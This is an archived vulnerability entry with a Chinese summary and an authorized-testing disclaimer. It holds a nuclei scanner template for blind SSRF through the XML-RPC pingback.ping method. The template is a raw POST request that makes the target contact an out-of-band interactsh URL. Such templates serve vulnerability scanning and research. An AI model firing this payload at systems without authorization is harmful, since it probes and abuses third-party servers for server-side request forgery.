---
title: 'xmlrpc-pingback-ssrf: XMLRPC Pingback SSRF'
cve: ''
severity: 高危
type: ''
vendor: ''
product: xmlrpc pingback ssrf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/xmlrpc-pingback-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/babBaMvuc_8U6A3YhFJk2ygg-EEAiO8DXM0NP8_DgIgeZD80wtMWYvfqyOz4Xj1fKRdAdLj-hek9EO_cJQ
references:
- https://github.com/geeknik/the-nuclei-templates/blob/main/xmlrpc-pingback-ssrf.yaml
- https://cybertamarin.medium.com/exploiting-wordpress-xmlrpc-php-turning-pingbacks-into-blind-ssrf-cyber-tamarin-b19ceb2267f9
- https://www.sentinelone.com/vulnerability-database/cve-2022-3590/
- https://security.alwaysdata.com/task/263
- https://hackerone.com/reports/1890719
- https://medium.com/@sauravkrish59/%EF%B8%8F-how-i-earned-150-by-exploiting-an-xml-rpc-ssrf-in-a-wordpress-site-51037eb58252
- https://s4e.io/tools/xmlrpc-pingback-ssrf-scanner
- https://www.invicti.com/web-application-vulnerabilities/wordpress-pingback-scanner
- https://github.com/ping-0day/templates/blob/main/xmlrpc-pingback-ssrf.yaml
- https://sudohunt.medium.com/xml-rpc-php-file-abuse-xmlrpc-php-blind-ssrf-via-wordpress-xml-rpc-pingback-ping-561e3476107d
- https://www.tenable.com/plugins/nessus/64453
- https://blog.wpsec.com/xml-rpc/
- https://www.sonarsource.com/blog/wordpress-core-unauthenticated-blind-ssrf
- https://support.plesk.com/hc/en-us/articles/12387359265815-CVE-2022-3590-WordPress-6-4-1-Unauth-Blind-SSRF-vulnerability
---

# xmlrpc-pingback-ssrf: XMLRPC Pingback SSRF

> 数据来源：[BiuPoC](https://poc.biu.life/ti/babBaMvuc_8U6A3YhFJk2ygg-EEAiO8DXM0NP8_DgIgeZD80wtMWYvfqyOz4Xj1fKRdAdLj-hek9EO_cJQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：xmlrpc pingback ssrf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

XMLRPC Pingback leads to SSRF.

## PoC

```yaml
id: xmlrpc-pingback-ssrf

info:
  name: XMLRPC Pingback SSRF
  author: geeknik
  severity: high
  description: XMLRPC Pingback leads to SSRF.
  reference:
    - https://hackerone.com/reports/406387
  classification:
    cwe-id: CWE-918
  metadata:
    max-request: 1
  tags: xmlrpc,hackerone,ssrf,generic,vuln

http:
  - raw:
      - |
        POST /xmlrpc/pingback HTTP/1.1
        Host: {{Hostname}}
        Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8

        <?xml version="1.0" encoding="UTF-8"?>
        <methodCall>
        <methodName>pingback.ping</methodName>
        <params>
        <param>
        <value>http://{{interactsh-url}}</value>
        </param>
        </params>
        </methodCall>

    matchers:
      - type: word
        part: interactsh_protocol
        words:
          - "http"
# digest: 490a004630440220078c158831ae48f7483e90f2652096a665d9e57aef745a0643289032a0015d6a0220127422cad9d2cf0cf0aa443db46e13710bfdeea1f0ce8f0cd0798ab9502525e6:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_xmlrpc-pingback-ssrf-xmlrpc-pingback-ssrf.yaml`](../../pocs/2025/2025_xmlrpc-pingback-ssrf-xmlrpc-pingback-ssrf.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/generic/xmlrpc-pingback-ssrf.yaml
- https://github.com/geeknik/the-nuclei-templates/blob/main/xmlrpc-pingback-ssrf.yaml
- https://cybertamarin.medium.com/exploiting-wordpress-xmlrpc-php-turning-pingbacks-into-blind-ssrf-cyber-tamarin-b19ceb2267f9
- https://www.sentinelone.com/vulnerability-database/cve-2022-3590/
- https://security.alwaysdata.com/task/263
- https://hackerone.com/reports/1890719
- https://medium.com/@sauravkrish59/%EF%B8%8F-how-i-earned-150-by-exploiting-an-xml-rpc-ssrf-in-a-wordpress-site-51037eb58252
- https://s4e.io/tools/xmlrpc-pingback-ssrf-scanner
- https://www.invicti.com/web-application-vulnerabilities/wordpress-pingback-scanner
- https://github.com/ping-0day/templates/blob/main/xmlrpc-pingback-ssrf.yaml
- https://sudohunt.medium.com/xml-rpc-php-file-abuse-xmlrpc-php-blind-ssrf-via-wordpress-xml-rpc-pingback-ping-561e3476107d
- https://www.tenable.com/plugins/nessus/64453
- https://blog.wpsec.com/xml-rpc/
- https://www.sonarsource.com/blog/wordpress-core-unauthenticated-blind-ssrf
- https://support.plesk.com/hc/en-us/articles/12387359265815-CVE-2022-3590-WordPress-6-4-1-Unauth-Blind-SSRF-vulnerability
